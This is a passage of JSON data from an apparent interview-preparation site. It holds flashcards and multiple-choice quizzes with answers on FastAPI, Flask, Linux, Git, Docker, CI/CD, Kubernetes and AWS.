loop","In a thread pool","In Celery","In a new process"],"a":1,"e":"So blocking libraries are fine there."},{"q":"BackgroundTasks are lost when…","o":["the client disconnects","the response is sent","the process restarts","the body is empty"],"a":2,"e":"Use a queue for work that must happen."},{"q":"What does OAuth2PasswordBearer verify?","o":["The signature","The role","Nothing, it only reads the token","The password"],"a":2,"e":"Your own dependency decodes it."},{"q":"MissingGreenlet usually means…","o":["a missing package","a relation was lazily loaded in async code","a blocked event loop","a closed pool"],"a":1,"e":"Load it with selectinload."},{"q":"How do you replace the database in a test?","o":["Edit the code","app.dependency_overrides","A global","lifespan"],"a":1,"e":"Clear it after the test."},{"q":"Which middleware sees the request first?","o":["The first one added","The last one added","The fastest","The CORS one"],"a":1,"e":"Each new middleware wraps the app."}],"id":"fastapi","title":"FastAPI","meta":"Pydantic, Depends, async, JWT, SQLAlchemy","lead":"FastAPI for interviews: parameters and response models, Pydantic 2, dependencies, def or async def, login with JWT, async SQLAlchemy, structure and testing."},{"n":24,"secs":[{"k":"","id":"fl-app","h":"Flask basics: routes, blueprints and the app factory","cards":[["Query parameter as a number","<code>request.args.get(\"page\", 1, type=int)</code>"],["Group routes in Flask","<code>Blueprint</code>"],["Function that builds the app","Application factory"]],"iq":[0,0,0,0,0],"play":1},{"k":"","id":"fl-context","h":"Application and request context","cards":[["Per-request storage in Flask","<code>g</code>"],["Open a context in a script","<code>with app.app_context():</code>"],["Cleanup that always runs","<code>teardown_appcontext</code>"]],"iq":[0,0,0,0,0],"play":1},{"k":"","id":"fl-db","h":"Databases, forms and login in Flask","cards":[["Connect an extension in the factory","<code>db.init_app(app)</code>"],["What signs the session cookie","<code>SECRET_KEY</code>"],["CSRF in Flask","Flask-WTF, <code>CSRFProtect</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"fl-testing","h":"Errors, testing and deployment","cards":[["Stop with a status from anywhere","<code>abort(404)</code>"],["Requests in tests without a server","<code>app.test_client()</code>"],["Real client address behind a proxy","<code>ProxyFix</code>"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"What does return {\"id\": 1}, 201 send?","o":["Text","JSON with status 201","A tuple","An error"],"a":1,"e":"Dicts become JSON, and the second value is the status."},{"q":"What is create_app() called?","o":["A blueprint","A context","The application factory","A proxy"],"a":2,"e":"It builds an app with given settings."},{"q":"What is a blueprint?","o":["A database schema","A group of routes you register on an app","A template","A test"],"a":1,"e":"Usually one for each feature."},{"q":"How long does g live?","o":["Until the server stops","Until sign-out","For one request","For one hour"],"a":2,"e":"Use the session or a database for anything longer."},{"q":"How can request be a global name and still be safe?","o":["It's copied","It uses a lock","It's a proxy to the current context","Flask is single-threaded"],"a":2,"e":"Context variables hold one value per thread or task."},{"q":"\"Working outside of application context\" is fixed by…","o":["importing request","with app.app_context():","restarting","debug=True"],"a":1,"e":"Scripts and jobs have no request."},{"q":"Where is Flask's default session stored?","o":["In memory","In Redis","In a signed cookie","In the database"],"a":2,"e":"The user can read it but not change it."},{"q":"Why db = SQLAlchemy() without an app?","o":["It's shorter","So init_app can connect it in the factory","For async","For tests only"],"a":1,"e":"Models can then import db without importing the app."},{"q":"Which protection does Flask not include?","o":["Template escaping","CSRF tokens","Signed cookies","Routing converters"],"a":1,"e":"Add Flask-WTF."},{"q":"How do you run Flask in production?","o":["flask run","python app.py","With Gunicorn","With debug=True"],"a":2,"e":"The development server isn't made for it."},{"q":"Which error handler catches abort(404) if both HTTPException and Exception have one?","o":["Exception","HTTPException","Both","Neither"],"a":1,"e":"Flask picks the most specific."},{"q":"request.get_json() with the content type text/plain gives…","o":["None","400","415","500"],"a":2,"e":"Unsupported media type. Broken JSON gives 400."}],"id":"flask","title":"Flask","meta":"App factory, contexts, extensions, testing","lead":"Flask for interviews: the application factory, blueprints, how request and g work, sessions, extensions, testing and deployment."},{"n":25,"secs":[{"k":"","id":"lx-files","h":"Files, permissions and users","cards":[["Permissions 750 in letters","<code>rwxr-x---</code>"],["Show permissions of every part of a path","<code>namei -l</code>"],["Delete protection in /tmp","The sticky bit"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"lx-proc","h":"Processes, signals and systemd","cards":[["Signal that can't be handled","<code>SIGKILL</code> (9)"],["Logs of one service, live","<code>journalctl -u name -f</code>"],["Load of 8 on 4 cores","Twice as much work as the CPU can do"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"lx-disk","h":"Disks, file systems and boot","cards":[["Test fstab without a restart","<code>mount -a</code>"],["Errors of the previous start","<code>journalctl -b -1 -p err</code>"],["Process number 1","systemd"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"lx-bash","h":"Shell scripts that don't break","cards":[["Default value for an argument","<code>${1:-default}</code>"],["Clean up when the script ends","<code>trap '…' EXIT</code>"],["All arguments, unchanged","<code>\"$@\"</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"lx-ssh","h":"SSH and server access","cards":[["Jump through a bastion","<code>ProxyJump</code>"],["Check the server's configuration","<code>sshd -t</code>"],["Copy only differences","<code>rsync -avz</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"lx-net","h":"Networking: IP, ports, DNS and load balancers","cards":[["Addresses in a /24","256"],["Test a new server before changing DNS","<code>curl --resolve</code>"],["Listen on all interfaces","<code>0.0.0.0</code>"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"lx-web","h":"TLS, reverse proxies and Nginx","cards":[["Check an Nginx configuration","<code>nginx -t</code>"],["App down behind a proxy","502 Bad Gateway"],["Many certificates on one IP","SNI"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"lx-cmds","h":"Read the output: what's going on here?","cards":[["Waiting for the disk in top","<code>wa</code>"],["Name doesn't exist","<code>NXDOMAIN</code>"],["Show the system calls of a process","<code>strace -p</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"lx-trouble","h":"\"The server is slow\": finding the cause","cards":[["Deleted files that still use space","<code>lsof +L1</code>"],["Find out-of-memory kills","<code>dmesg -T</code> or <code>journalctl -k</code>"],["Memory that programs can still get","The <code>available</code> column of <code>free</code>"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"Which permissions does chmod 640 give?","o":["rw-rw-r--","rw-r-----","rwxr-----","rw-------"],"a":1,"e":"Owner read and write, group read, others nothing."},{"q":"What do you need on every directory in a path to open a file?","o":["r","w","x","s"],"a":2,"e":"x lets you enter the directory."},{"q":"Which signal does plain kill send?","o":["SIGKILL","SIGINT","SIGHUP","SIGTERM"],"a":3,"e":"The process can clean up before it ends."},{"q":"df -h shows free space, but files can't be created. What's likely?","o":["Bad RAM","No free inodes","Wrong time","Swap is full"],"a":1,"e":"Check df -i."},{"q":"You deleted a huge log, but the disk stays full. Why?","o":["df is cached","The file is in the trash","A process still has it open","ext4 is slow"],"a":2,"e":"lsof +L1 shows it."},{"q":"What does set -o pipefail change?","o":["Pipes get faster","A pipeline fails if any command in it fails","Errors are ignored","Output is hidden"],"a":1,"e":"Without it only the last command counts."},{"q":"Why sort before uniq?","o":["For nicer output","uniq only compares neighbouring lines","uniq needs numbers","It's faster"],"a":1,"e":"Otherwise duplicates stay."},{"q":"\"Connection timed out\" most likely means…","o":["the port is closed","packets are dropped, often by a firewall","the certificate is wrong","DNS works too slowly"],"a":1,"e":"A closed port gives \"refused\"."},{"q":"How many addresses does a /25 have?","o":["64","128","256","512"],"a":1,"e":"32 − 25 = 7 bits."},{"q":"Which record points a name to another name?","o":["A","MX","CNAME","NS"],"a":2,"e":"It can't be used at the root of a domain."},{"q":"The proxy returns 502. What's the first suspect?","o":["DNS","The browser","The app behind it isn't running or listens elsewhere","The TTL"],"a":2,"e":"504 would mean that it's too slow."},{"q":"Which number shows the memory programs can still get?","o":["free","buff/cache","available","shared"],"a":2,"e":"Linux uses free memory as a cache."},{"q":"systemctl enable app …","o":["starts it now","starts it at boot","restarts it on failure","shows its logs"],"a":1,"e":"Add --now for both."},{"q":"Which option lets a server start even if a disk in /etc/fstab is missing?","o":["defaults","nofail","noatime","ro"],"a":1,"e":"And mount -a tests the file before a restart."},{"q":"Which SSH option goes through a bastion without exposing your key there?","o":["ForwardAgent","ProxyJump","PermitRootLogin","-R"],"a":1,"e":"The private key stays on your computer."},{"q":"top shows 90% wa. What's the server waiting for?","o":["The network","More users","The disk","A password"],"a":2,"e":"Look at iostat next."}],"id":"linux","title":"Linux and Networking","meta":"Processes, disks, Bash, SSH, DNS, Nginx","lead":"The base of every DevOps interview: files and permissions, processes and systemd, shell scripts, IP and DNS, TLS and proxies, and finding out why a server is slow."},{"n":26,"secs":[{"k":"","id":"gt-core","h":"How Git stores your work","cards":[["Show what will be committed","<code>git diff --staged</code>"],["Stop tracking a file but keep it","<code>git rm --cached file</code>"],["Merge with two parents is called","A merge commit"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"gt-undo","h":"Undo and rescue","cards":[["Undo the last commit, keep changes staged","<code>git reset --soft HEAD~1</code>"],["Find the commit that broke something","<code>git bisect</code>"],["Safer forced push","<code>--force-with-lease</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"gt-flow","h":"Branching, releases and large repositories","cards":[["Commit prefix for a new feature","<code>feat:</code>"],["Only the newest commit in CI","<code>git clone --depth 1</code>"],["Reviewers chosen by path","<code>CODEOWNERS</code>"]],"viz":"gitgraph","iq":[0,0,0,0,0,0]},{"k":"","id":"gt-cases","h":"Git situations: what would you do?","cards":[["Commit only parts of a file","<code>git add -p</code>"],["Second branch in another folder","<code>git worktree add</code>"],["Find the commit that added a text","<code>git log -S 'text'</code>"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"What is a branch?","o":["A copy of all files","A pointer to a commit","A folder on the server","A list of changes"],"a":1,"e":"Creating one is nearly free."},{"q":"What does git diff --staged compare?","o":["Files and index","Index and last commit","Two branches","Local and remote"],"a":1,"e":"It shows what the next commit will contain."},{"q":"A faulty commit is already on the shared main branch. How do you undo it?","o":["git reset --hard","git revert","git commit --amend","git clean"],"a":1,"e":"The history of the others stays valid."},{"q":"Which reset keeps your changes staged?","o":["--hard","--mixed","--soft","--merge"],"a":2,"e":"Only the branch moves."},{"q":"Where do you find commits after a wrong reset?","o":["git stash list","git log","git reflog","git remote"],"a":2,"e":"It records every position of HEAD."},{"q":"What can git reset --hard destroy for good?","o":["Pushed commits","Uncommitted changes","Tags","Other branches"],"a":1,"e":"They were never stored."},{"q":"What's the golden rule of rebasing?","o":["Only on Fridays","Always squash","Never rebase commits that others use","Only with --force"],"a":2,"e":"New hashes would be created."},{"q":"Which push is safer after a rebase of your own branch?","o":["--force","--force-with-lease","--tags","--all"],"a":1,"e":"It refuses if somebody else has pushed."},{"q":"Which command finds the commit that introduced a bug by halving?","o":["git blame","git grep","git bisect","git show"],"a":2,"e":"With run it works automatically."},{"q":".gitignore has no effect on config.env. Why?","o":["Wrong folder","The file is already tracked","Git needs a restart","It's too small"],"a":1,"e":"Use git rm --cached."},{"q":"A secret was pushed to GitHub. What comes first?","o":["Rewrite the history","Delete the repository","Replace the secret","Make it private"],"a":2,"e":"It may have been copied already."},{"q":"A breaking change in an API. Which part of the version rises?","o":["Patch","Minor","Major","Build"],"a":2,"e":"MAJOR.MINOR.PATCH."},{"q":"What does a merge queue prevent?","o":["Merge commits","Changes that are green alone but break together","Large files","Force pushes"],"a":1,"e":"It tests them in order."}],"id":"git","title":"Git","meta":"Objects, undo, branching, real situations","lead":"Git beyond add and commit: what a branch really is, the right undo for each situation, branching strategies and releases, and how to get out of a mess."},{"n":27,"secs":[{"k":"","id":"dk-what","h":"Containers, images and virtual machines","cards":[["Limits the view of a container","Namespaces"],["Limits CPU and memory","Cgroups"],["Standard for container images","OCI"]],"iq":[0,0,0,0,0]},{"k":"","id":"dk-file","h":"Writing a good Dockerfile","cards":[["Files that stay out of the build","<code>.dockerignore</code>"],["Only documentation, opens nothing","<code>EXPOSE</code>"],["Secret for one build step","<code>RUN --mount=type=secret</code>"]],"viz":"dkcache","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"dk-run","h":"Networks, volumes and running containers","cards":[["Host port 8080 to container port 3000","<code>-p 8080:3000</code>"],["Shell in a running container","<code>docker exec -it name sh</code>"],["Mount your code during development","Bind mount"]],"iq":[0,0,0,0,0]},{"k":"","id":"dk-compose","h":"Docker Compose","cards":[["Start and wait until everything is healthy","<code>docker compose up -d --wait</code>"],["Service that starts only when asked for","<code>profiles</code>"],["Sync code into a running container","<code>docker compose watch</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"dk-registry","h":"Registries, tags and images for several platforms","cards":[["Tag that can't be overwritten","Immutable tag"],["Build for amd64 and arm64","<code>docker buildx build --platform …</code>"],["Local copy of a foreign registry","Pull-through cache"]],"iq":[0,0,0,0,0]},{"k":"","id":"dk-secure","h":"Small and secure images","cards":[["List of everything in an image","SBOM"],["Take away all special rights","<code>--cap-drop ALL</code>"],["C library in Alpine","musl"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"dk-review","h":"Review this Dockerfile","cards":[["Show every layer of an image","<code>docker history</code>"],["Logs from Python immediately","<code>PYTHONUNBUFFERED=1</code>"],["Order of a review","Security, correctness, speed, size"]],"iq":[0,0,0,0,0]},{"k":"","id":"dk-trouble","h":"Docker problems and exit codes","cards":[["128 + 9","137, killed"],["Small init process for PID 1","<code>docker run --init</code>"],["\"exec format error\"","Wrong CPU architecture"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"What's the main difference between a container and a VM?","o":["Containers are only for Linux apps","Containers share the host's kernel","VMs have no network","Containers are always safer"],"a":1,"e":"That makes them small and fast."},{"q":"Which feature limits a container's memory?","o":["Namespaces","Cgroups","Overlayfs","Seccomp"],"a":1,"e":"Namespaces limit what it sees."},{"q":"Which order uses the cache best?","o":["COPY . . then npm ci","COPY package files, npm ci, COPY . .","npm ci then COPY package files","It doesn't matter"],"a":1,"e":"Code changes more often than dependencies."},{"q":"What does EXPOSE 3000 do?","o":["Opens the port","Starts a server","It documents the port","Blocks other ports"],"a":2,"e":"Only -p publishes it."},{"q":"docker run image x: what does x replace?","o":["ENTRYPOINT","CMD","ENV","USER"],"a":1,"e":"The entrypoint stays."},{"q":"A container reaches the database in the same network by…","o":["localhost","the host's IP","the container's name","EXPOSE"],"a":2,"e":"localhost is the container itself."},{"q":"Where should a database container keep its data?","o":["In the image","In the writable layer","In a volume","In /tmp"],"a":2,"e":"The layer is deleted with the container."},{"q":"Exit code 137 often means…","o":["command not found","a normal stop","out of memory","wrong architecture"],"a":2,"e":"128 + 9, SIGKILL."},{"q":"depends_on without a condition waits for…","o":["a successful health check","the start of the container","the first request","the end of migrations"],"a":1,"e":"Use condition: service_healthy."},{"q":"Why multi-stage builds?","o":["More layers","Build tools stay out of the final image","Parallel containers","Automatic updates"],"a":1,"e":"The image gets smaller and safer."},{"q":"A secret is needed for one build step. What's right?","o":["ARG","ENV","COPY and delete later","RUN --mount=type=secret"],"a":3,"e":"The other ways leave it in the image or its history."},{"q":"Mounting /var/run/docker.sock into a container gives it…","o":["faster builds","read access to logs","control over the host","its own daemon"],"a":2,"e":"It can start a container with the whole disk."},{"q":"Which reference never changes its content?","o":["myapp:latest","myapp:1.2","myapp@sha256:…","myapp:prod"],"a":2,"e":"Tags can be moved."},{"q":"How do you release an image that staging has already tested?","o":["Build it again","Give the same digest a release tag","Push latest","Use docker commit"],"a":1,"e":"The content stays identical."},{"q":"Why does a CI machine need a registry cache for builds?","o":["It has no internet","It starts without any local layers","Docker forbids local caches","Tags would collide"],"a":1,"e":"--cache-from and --cache-to share it between runs."}],"id":"docker","title":"Docker","meta":"Images, caching, Compose, registries, reviews","lead":"Docker for interviews: what a container really is, a Dockerfile that builds fast, networks and volumes, Compose, small and safe images, and what exit codes tell you."},{"n":28,"secs":[{"k":"","id":"ci-pipeline","h":"What a good pipeline looks like","cards":[["Four DORA measures","Frequency, lead time, failure rate, recovery time"],["Hide unfinished work on main","Feature flag"],["Safe database changes","Expand and contract"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ci-actions","h":"GitHub Actions","cards":[["Order of two jobs","<code>needs</code>"],["Run a job for several versions","<code>strategy.matrix</code>"],["Cancel outdated runs","<code>concurrency</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ci-jenkins","h":"Jenkins","cards":[["Pipeline for every branch automatically","Multibranch pipeline"],["Common steps for many teams","Shared library"],["Describe the controller as YAML","Configuration as Code (JCasC)"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ci-gitlab","h":"GitLab CI","cards":[["Start before the stage is finished","<code>needs</code>"],["Pod for each job","Kubernetes executor"],["One pipeline instead of two per merge request","<code>workflow: rules</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ci-deploy","h":"Rolling, blue-green and canary","cards":[["1% of the users first","Canary"],["Two complete environments","Blue-green"],["In production but not visible yet","Feature flag"]],"viz":"deploys","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"ci-secure","h":"Securing the pipeline","cards":[["Known holes in dependencies","SCA"],["List of the contents of a build","SBOM"],["Short-lived cloud access for CI","OIDC"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"ci-trouble","h":"Pipeline problems: what would you do?","cards":[["Only one deployment at a time in GitHub Actions","<code>concurrency</code>"],["Where to look first in a slow pipeline","The longest path"],["Test that fails only sometimes","Flaky test"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"Every version that passes the tests goes live automatically. That's…","o":["continuous integration","continuous delivery","continuous deployment","trunk-based development"],"a":2,"e":"With delivery, a person decides."},{"q":"Why build the image only once?","o":["To save disk space","So production gets what was tested","Registries allow one push","For the cache"],"a":1,"e":"Only configuration differs between environments."},{"q":"Which isn't a DORA metric?","o":["Deployment frequency","Change failure rate","Lines of code","Lead time for changes"],"a":2,"e":"The fourth one is the recovery time."},{"q":"Jobs a and b have no needs. How do they run?","o":["a, then b","At the same time","Only a","In random order on one machine"],"a":1,"e":"needs sets an order."},{"q":"How does a job get short-lived AWS credentials?","o":["A secret with keys","OIDC and a role","The cache","An artifact"],"a":1,"e":"It needs id-token: write."},{"q":"Which strategy needs two full environments?","o":["Rolling","Canary","Blue-green","Recreate"],"a":2,"e":"In return, the rollback takes seconds."},{"q":"A canary gets 5% of traffic. What do you compare it with?","o":["Yesterday's numbers","The old version at the same time","The staging system","Nothing"],"a":1,"e":"Everything else may have changed since yesterday."},{"q":"A column must be renamed without downtime. How?","o":["One migration at night","Add the new one, switch, remove the old one later","Lock the table","Use blue-green"],"a":1,"e":"Expand and contract."},{"q":"Why is a tag such as @v7 a risk for an action?","o":["It's slow","It can be moved to other code","It expires","It needs a token"],"a":1,"e":"A full commit hash can't change."},{"q":"What's the danger of pull_request_target?","o":["It's deprecated","It has no logs","It runs with your secrets for pull requests from strangers","It skips tests"],"a":2,"e":"Never run the stranger's code there."},{"q":"An access key was pushed to a public repository. First step?","o":["Delete the commit","Replace the key","Make the repository private","Inform the team"],"a":1,"e":"Assume it has been copied."},{"q":"Where should Jenkins builds run?","o":["On the controller","On agents","In the browser","In the database"],"a":1,"e":"The controller holds all secrets."},{"q":"What does a feature flag separate?","o":["Frontend and backend","Tests and code","Deployment and release","CI and CD"],"a":2,"e":"The code is live but not visible."},{"q":"In GitLab, how does a later stage get the files of an earlier job?","o":["Through the cache","Through artifacts","Through variables","Automatically from the runner's disk"],"a":1,"e":"The cache may be missing."},{"q":"A test fails about once in ten runs. What's the best reaction?","o":["Restart until it's green","Ignore it","Isolate it, name an owner and find the cause","Delete all tests"],"a":2,"e":"A retry only hides it."}],"id":"cicd","title":"CI/CD","meta":"GitHub Actions, GitLab, Jenkins, releases","lead":"Pipelines for interviews: what a good one looks like, GitHub Actions and Jenkins, rolling, blue-green and canary releases, and keeping the pipeline safe."},{"n":29,"secs":[{"k":"","id":"k8-arch","h":"How Kubernetes works","cards":[["Database of the cluster","etcd"],["Agent on each node","kubelet"],["Loop of compare and correct","Reconciliation"]],"viz":"k8apply","iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"k8-kubectl","h":"Working fast with kubectl","cards":[["Documentation of a field","<code>kubectl explain</code>"],["Replace all pods step by step","<code>kubectl rollout restart</code>"],["Difference between file and cluster","<code>kubectl diff -f</code>"]],"iq":[0,0,0,0,0]},{"k":"","id":"k8-work","h":"Pods, Deployments and other workloads","cards":[["One pod on every node","DaemonSet"],["Runs to the end once","Job"],["Fixed names and volumes","StatefulSet"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"k8-net","h":"Services, DNS and the Gateway API","cards":[["Default Service type","ClusterIP"],["Successor of Ingress","Gateway API"],["Address of service x in namespace y","<code>x.y.svc.cluster.local</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"k8-config","h":"Configuration, Secrets and storage","cards":[["Temporary folder of a pod","<code>emptyDir</code>"],["Request for storage","PersistentVolumeClaim"],["Brings vault secrets into the cluster","External Secrets Operator"]],"iq":[0,0,0,0,0]},{"k":"","id":"k8-health","h":"Probes, rollouts and resources","cards":[["Go back to the last version","<code>kubectl rollout undo</code>"],["Requests equal limits","Class Guaranteed"],["Pause before SIGTERM","<code>preStop</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"k8-scale","h":"Scaling and scheduling","cards":[["Scale by queue length","KEDA"],["Protects during node upgrades","PodDisruptionBudget"],["Why is a pod Pending?","<code>kubectl describe pod</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"k8-secure","h":"RBAC and pod security","cards":[["Test a permission","<code>kubectl auth can-i</code>"],["Strictest pod security level","<code>restricted</code>"],["Cloud rights without keys on EKS","EKS Pod Identity or IRSA"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"k8-helm","h":"Helm, Kustomize and GitOps","cards":[["Roll back automatically on failure","<code>helm upgrade --atomic</code>"],["Apply a Kustomize folder","<code>kubectl apply -k</code>"],["Difference between Git and cluster","Drift"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"k8-argo","h":"Argo CD in practice","cards":[["Delete what's no longer in Git","<code>prune</code>"],["One template for many clusters","ApplicationSet"],["Job before the sync","<code>PreSync</code> hook"]],"viz":"argosync","iq":[0,0,0,0,0,0]},{"k":"","id":"k8-ops","h":"Custom resources, operators and service mesh","cards":[["Teaches the API a new kind","CustomResourceDefinition"],["Object hangs in Terminating because of a…","Finalizer"],["Encryption between services without code","mTLS through a service mesh"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"k8-upgrade","h":"Cluster upgrades, backup and etcd","cards":[["Move pods away from a node","<code>kubectl drain</code>"],["Backup of cluster and volumes","Velero"],["Kubernetes releases per year","Three"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"k8-trouble","h":"Kubernetes troubleshooting","cards":[["Output of the crashed container","<code>kubectl logs --previous</code>"],["Test a pod without its Service","<code>kubectl port-forward</code>"],["Container for debugging in a running pod","<code>kubectl debug</code>"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"Where is the state of the cluster stored?","o":["In the kubelet","In etcd","In the scheduler","In CoreDNS"],"a":1,"e":"Only the API server talks to it directly."},{"q":"Who starts the containers on a node?","o":["The scheduler","kube-proxy","The kubelet","The controller manager"],"a":2,"e":"Through the container runtime."},{"q":"A log agent must run on every node. Which object?","o":["Deployment","DaemonSet","Job","StatefulSet"],"a":1,"e":"New nodes get a pod too."},{"q":"Which workload gives pods fixed names and their own volumes?","o":["Deployment","ReplicaSet","DaemonSet","StatefulSet"],"a":3,"e":"For databases and similar systems."},{"q":"What happens when a readiness probe fails?","o":["The container restarts","The pod is deleted","The pod gets no more traffic","The node is drained"],"a":2,"e":"Only liveness restarts."},{"q":"A container goes over its memory limit. What happens?","o":["It's slowed down","It's killed","It's moved","Nothing"],"a":1,"e":"OOMKilled, exit code 137."},{"q":"A Service has no endpoints. What do you check?","o":["The node's disk","Labels, selector and readiness","The image tag","etcd"],"a":1,"e":"Only ready pods with matching labels are listed."},{"q":"Are Secrets encrypted by default?","o":["Yes, with AES","No, only base64 encoded","Yes, per namespace","Only in files"],"a":1,"e":"Turn on encryption at rest."},{"q":"The HPA shows unknown for CPU. What's often missing?","o":["A Service","A CPU request","A volume","An Ingress"],"a":1,"e":"The percentage is based on the request."},{"q":"What does a taint do?","o":["Attracts pods","Keeps pods away that don't tolerate it","Limits CPU","Encrypts traffic"],"a":1,"e":"A toleration allows, but doesn't attract."},{"q":"What protects against too many pods going down during a node upgrade?","o":["HPA","A taint","A PodDisruptionBudget","A liveness probe"],"a":2,"e":"It applies to planned interruptions."},{"q":"A pod is in CrashLoopBackOff. Which command shows the last output?","o":["kubectl top","kubectl logs --follow","kubectl logs --previous","kubectl get events"],"a":2,"e":"The current container may not have written anything yet."},{"q":"In GitOps, how do you roll back?","o":["kubectl edit","git revert","Delete the pods","helm uninstall"],"a":1,"e":"The cluster then follows Git."},{"q":"What's the successor of Ingress?","o":["NodePort","kube-proxy","Gateway API","CoreDNS"],"a":2,"e":"It separates the roles of platform and app teams."},{"q":"Argo CD shows Synced and Degraded. What's true?","o":["Git and cluster differ","The cluster matches Git, but the app has a problem","Argo CD is offline","Nothing was deployed"],"a":1,"e":"Sync and health are two different questions."},{"q":"In which order do you upgrade a cluster?","o":["Nodes, then control plane","Control plane, then nodes","All at once","kubelet, then kubectl"],"a":1,"e":"A kubelet must never be newer than the API server."},{"q":"Which command shows what apply would change?","o":["kubectl get","kubectl explain","kubectl diff","kubectl wait"],"a":2,"e":"It compares your file with the cluster."},{"q":"A CRD is installed, but objects of this kind do nothing. What's missing?","o":["A Service","An operator","A node","A namespace"],"a":1,"e":"The CRD only stores data."}],"id":"kubernetes","title":"Kubernetes","meta":"Workloads, kubectl, probes, Argo CD, upgrades","lead":"Kubernetes from kubectl apply to production: workloads, Services and the Gateway API, configuration, probes, scaling, security, Helm, GitOps and troubleshooting."},{"n":30,"secs":[{"k":"","id":"aw-iam","h":"Accounts, regions and IAM","cards":[["Maximum rights for a whole account","Service control policy"],["Temporary credentials come from","AWS STS"],["Sign-in for people","IAM Identity Center with MFA"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"aw-vpc","h":"VPC: subnets, gateways and security groups","cards":[["Free private way to S3","Gateway endpoint"],["Log of accepted and rejected connections","VPC Flow Logs"],["Shell on a server without open ports","Session Manager"]],"viz":"awsvpc","iq":[0,0,0,0,0,0]},{"k":"","id":"aw-compute","h":"EC2, containers and Lambda","cards":[["Containers without servers","Fargate"],["Servers with up to 90% discount","Spot"],["Time limit of Lambda","15 minutes"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"aw-edge","h":"Route 53, CloudFront and WAF","cards":[["Region for CloudFront certificates","us-east-1"],["Send 10% of users to a new stack","Weighted routing"],["Blocks SQL injection at the edge","AWS WAF"]],"viz":"awedge","iq":[0,0,0,0,0,0]},{"k":"","id":"aw-storage","h":"S3, EBS and EFS","cards":[["Upload directly from the browser","Presigned URL"],["Fast disk that loses its data at stop","Instance store"],["Move old objects automatically","Lifecycle rule"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"aw-data","h":"Databases, queues and events","cards":[["Automatic takeover in another zone","Multi-AZ"],["Failed messages go to the","Dead-letter queue"],["Reads the whole DynamoDB table","<code>Scan</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"aw-serverless","h":"Serverless: API Gateway, Step Functions, events","cards":[["Keep Lambda instances warm","Provisioned concurrency"],["Undo earlier steps after a failure","Saga pattern"],["Flow with steps, waits and retries","Step Functions"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"aw-ops","h":"CloudWatch, CloudTrail and security services","cards":[["Suspicious activity in the account","GuardDuty"],["Password with automatic rotation","Secrets Manager"],["History of a resource's configuration","AWS Config"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"aw-design","h":"Designing for availability and cost","cards":[["Maximum data loss","RPO"],["Maximum time until recovery","RTO"],["Everything runs small in a second region","Warm standby"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"aw-trouble","h":"AWS situations: what would you do?","cards":[["Finds what blocks a network path","Reachability Analyzer"],["Give a new server time before health checks count","Health check grace period"],["Keep a database when the stack is deleted","<code>DeletionPolicy: Retain</code> or <code>Snapshot</code>"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"A policy has an Allow, and another one a Deny for the same action. Result?","o":["Allowed","Denied","The newer one wins","An error"],"a":1,"e":"An explicit Deny always wins."},{"q":"How should an EC2 app access S3?","o":["Access keys in a file","An IAM role (instance profile)","The root user","A public bucket"],"a":1,"e":"The credentials are temporary."},{"q":"What makes a subnet public?","o":["A public IP","The name","A route to an internet gateway","A NAT gateway"],"a":2,"e":"NAT only allows the way out."},{"q":"Which firewall remembers connections?","o":["Security group","Network ACL","Route table","Internet gateway"],"a":0,"e":"With a network ACL you must also allow the answers."},{"q":"Private servers load many files from S3. How do you save NAT costs?","o":["Larger NAT gateway","A gateway endpoint for S3","A public subnet","VPC peering"],"a":1,"e":"It's free of charge."},{"q":"A job runs for 40 minutes. Which service doesn't fit?","o":["Fargate","EC2","Lambda","AWS Batch"],"a":2,"e":"Its limit is 15 minutes."},{"q":"Which load balancer routes by URL path?","o":["NLB","ALB","Gateway endpoint","Route 53"],"a":1,"e":"It understands HTTP."},{"q":"Many servers need the same file system. Which service?","o":["EBS","S3 Glacier","EFS","Instance store"],"a":2,"e":"EBS belongs to one server."},{"q":"How does a browser upload directly to S3?","o":["With IAM keys in JavaScript","With a presigned URL","With a public bucket","It can't"],"a":1,"e":"It's valid for a short time and one object."},{"q":"What is Multi-AZ in RDS for?","o":["Faster reads","Surviving a failure","Cheaper storage","Backups"],"a":1,"e":"Read replicas are for reading."},{"q":"Three services must each receive every order event. What fits best?","o":["One SQS queue","SNS with a queue for each service","One Lambda","A cron job"],"a":1,"e":"SNS copies the message to 